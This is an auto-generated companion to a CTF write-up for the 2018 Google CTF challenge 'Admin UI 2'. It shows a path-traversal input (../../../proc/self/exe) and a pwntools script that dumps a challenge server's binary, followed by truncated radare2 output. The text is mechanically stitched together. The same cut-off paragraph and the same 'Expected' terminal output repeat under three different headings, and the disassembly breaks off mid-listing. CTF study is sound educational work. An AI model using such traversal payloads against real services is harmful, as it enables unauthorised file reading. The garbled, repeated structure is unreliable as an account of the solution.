# ADMIN UI 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F78B9E43AFB39612`
> Repository: Dvd848/CTFs
> Original path: 2018_GoogleCTF_BQ/Admin_UI_2.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI_2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** 2018 GoogleCTF BQ
**Difficulty:** 

## Description

That first flag was a dud, but I think using a similar trick to get the full binary file might be needed here. There is a least one password in there somewhere. Maybe reversing this will give you access to the authenticated area, then you can turn up the heat… literally.

## Concept

That first flag was a dud, but I think using a similar trick to get the full binary file might be needed here. There is a least one password in there somewhere. Maybe reversing this will give you access to the authenticated area, then you can turn up the heat… literally.

## Objective

Reproduce the documented solution for ADMIN UI 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

netcat, python, pwntools, file, radare2

## Phases

### exploitation: Solution:

Let's use the same trick from Admin UI to get the full binary: So we know the binary path, we can either use the relative path (../../../home/user/main) or just dump ../../../proc/self/exe. Using the following Python script, we read the binary: Output: Let's reverse it: In main, the interesting part is the one that calls primary_login after entering 1: This corresponds to the following behavior: root@kali:/media/sf_CTFs/google/adminui2# nc mngmnt-iface.ctfcompetition.com 1337 === Management Inte

Documented artifact:
root@kali:/media/sf_CTFs/google/adminui2# nc mngmnt-iface.ctfcompetition.com 1337
=== Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit
2
The following patchnotes were found:
 - Version0.2
 - Version0.3
Which patchnotes should be shown?
../../../proc/self/cmdline
./main === Management Interface ===
 1) Service access
 2) Read EULA/patch notes
 3) Quit

**Expected:** root@kali:/media/sf_CTFs/google/adminui2# python exploit.py
[+] Opening connection to mngmnt-iface.ctfcompetition.com on port 1337: Done
[*] Read EULA/patch notes: ../../../proc/self/exe
[*] Writing binary to admin_ui_2
[*] Closed connection to mngmnt-iface.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/adminui2# file admin_ui_2
admin_ui_2: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=e78c178ffb1ddc700123dbda1a49a695fafd6c84, with debug_info, not stripped
...
root@kali:/media/sf_CTFs/google/adminui2# r2 admin_ui_2
 -- You can redefine descriptive commands in the hud file and using the 'V_' command.
[0x41414150]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x41414150]> afl
0x00400a40    3 23           sym._init
0x00400a70    1 6            sym.imp.printf
0x00400a80    1 6            sym.imp.close
0x00400a90    1 6            sym.imp.puts
0x00400aa0    1 6            sym.imp.exit
0x00400a

### exploitation: Solution: (command 2)

Let's use the same trick from Admin UI to get the full binary: So we know the binary path, we can either use the relative path (../../../home/user/main) or just dump ../../../proc/self/exe. Using the following Python script, we read the binary: Output: Let's reverse it: In main, the interesting part is the one that calls primary_login after entering 1: This corresponds to the following behavior: root@kali:/media/sf_CTFs/google/adminui2# nc mngmnt-iface.ctfcompetition.com 1337 === Management Inte

```python
from pwn import *

r = remote("mngmnt-iface.ctfcompetition.com", 1337)

MENU_START = "=== Management Interface ===\n"

def read_menu():
    r.recvuntil("3) Quit")

def read_notes(path):
    read_menu()
    r.sendline("2")
    r.sendlineafter("Which patchnotes should be shown?\n", path)
    log.info("Read EULA/patch notes: {}".format(path))
    out = r.recvuntil(MENU_START, drop=True)
    return out

binary = read_notes("../../../proc/self/exe")
target_file = "admin_ui_2"
log.info("Writing binary to {}".format("admin_ui_2"))
write(target_file, binary)
```

**Expected:** root@kali:/media/sf_CTFs/google/adminui2# python exploit.py
[+] Opening connection to mngmnt-iface.ctfcompetition.com on port 1337: Done
[*] Read EULA/patch notes: ../../../proc/self/exe
[*] Writing binary to admin_ui_2
[*] Closed connection to mngmnt-iface.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/adminui2# file admin_ui_2
admin_ui_2: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=e78c178ffb1ddc700123dbda1a49a695fafd6c84, with debug_info, not stripped
...
root@kali:/media/sf_CTFs/google/adminui2# r2 admin_ui_2
 -- You can redefine descriptive commands in the hud file and using the 'V_' command.
[0x41414150]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x41414150]> afl
0x00400a40    3 23           sym._init
0x00400a70    1 6            sym.imp.printf
0x00400a80    1 6            sym.imp.close
0x00400a90    1 6            sym.imp.puts
0x00400aa0    1 6            sym.imp.exit
0x00400a

### exploitation: Solution: (command 3)

Let's use the same trick from Admin UI to get the full binary: So we know the binary path, we can either use the relative path (../../../home/user/main) or just dump ../../../proc/self/exe. Using the following Python script, we read the binary: Output: Let's reverse it: In main, the interesting part is the one that calls primary_login after entering 1: This corresponds to the following behavior: root@kali:/media/sf_CTFs/google/adminui2# nc mngmnt-iface.ctfcompetition.com 1337 === Management Inte

Documented artifact:
|                      
                  |                      
              .------------------------. 
              |  0x41414747 [gy]       | 
              | ; 1                    | 
              | cmp eax, 1             | 
              | jne 0x41414935;[gx]    | 
              `------------------------' 
                      f t                
                      | |                
                      | |                
                      | |                
                      | |                
                      | |                
                      | |                
                      | '------------.   
     .----------------'              |   
     |                               |   
     |                               |   
     |                               |   
     |                               |   
     |                               |   
     |                               |   
 .---------------------------

**Expected:** root@kali:/media/sf_CTFs/google/adminui2# python exploit.py
[+] Opening connection to mngmnt-iface.ctfcompetition.com on port 1337: Done
[*] Read EULA/patch notes: ../../../proc/self/exe
[*] Writing binary to admin_ui_2
[*] Closed connection to mngmnt-iface.ctfcompetition.com port 1337
root@kali:/media/sf_CTFs/google/adminui2# file admin_ui_2
admin_ui_2: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=e78c178ffb1ddc700123dbda1a49a695fafd6c84, with debug_info, not stripped
...
root@kali:/media/sf_CTFs/google/adminui2# r2 admin_ui_2
 -- You can redefine descriptive commands in the hud file and using the 'V_' command.
[0x41414150]> aa
[WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
WARNING: r_bin_get_vaddr: assertion 'bin && paddr != UT64_MAX' failed (line 1382)
[x] Analyze all flags starting with sym. and entry0 (aa)
[0x41414150]> afl
0x00400a40    3 23           sym._init
0x00400a70    1 6            sym.imp.printf
0x00400a80    1 6            sym.imp.close
0x00400a90    1 6            sym.imp.puts
0x00400aa0    1 6            sym.imp.exit
0x00400a

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_GoogleCTF_BQ/Admin_UI_2.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI_2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
